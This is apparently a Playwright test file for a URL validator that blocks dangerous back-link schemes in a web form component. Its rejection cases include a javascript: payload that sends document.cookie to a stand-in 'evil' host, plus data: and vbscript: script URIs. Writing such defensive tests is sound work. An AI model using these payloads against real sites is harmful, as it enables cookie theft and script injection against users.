import { test, expect } from '@playwright/test';

import { safeFormBackUrl } from '../../app/components/forms/FormCanvas.tsx';

/**
 * `fromUrl` is reader-controlled: anyone can open a public form with any
 * query string, not only a link the webapp actually built. `safeFormBackUrl`
 * is the one gate between that value and an `<a href>` — tested directly
 * because an HTTP-level test of the rendered page would still pass if this
 * check were ever deleted (the link would just execute the attacker's
 * `javascript:` URI instead of refusing it).
 */
test.describe('safeFormBackUrl', () => {
  test('accepts an absolute https URL', () => {
    expect(safeFormBackUrl('https://app.classmoji.io/student/cs52/assignments')).toBe(
      'https://app.classmoji.io/student/cs52/assignments'
    );
  });

  test('accepts an absolute http URL (local dev)', () => {
    expect(safeFormBackUrl('http://localhost:3000/student/cs52/assignments')).toBe(
      'http://localhost:3000/student/cs52/assignments'
    );
  });

  test('refuses a javascript: URI', () => {
    expect(safeFormBackUrl("javascript:fetch('https://evil/steal?c='+document.cookie)")).toBeNull();
  });

  test('refuses a data: URI', () => {
    expect(safeFormBackUrl('data:text/html,<script>alert(1)</script>')).toBeNull();
  });

  test('refuses a vbscript: URI', () => {
    expect(safeFormBackUrl('vbscript:msgbox(1)')).toBeNull();
  });

  test('refuses a bare relative path — not absolute, so not parseable with no base', () => {
    expect(safeFormBackUrl('/student/cs52/assignments')).toBeNull();
  });

  test('refuses an empty string', () => {
    expect(safeFormBackUrl('')).toBeNull();
  });

  test('refuses a value past the length cap', () => {
    const giant = 'https://app.classmoji.io/' + 'a'.repeat(3000);
    expect(safeFormBackUrl(giant)).toBeNull();
  });
});
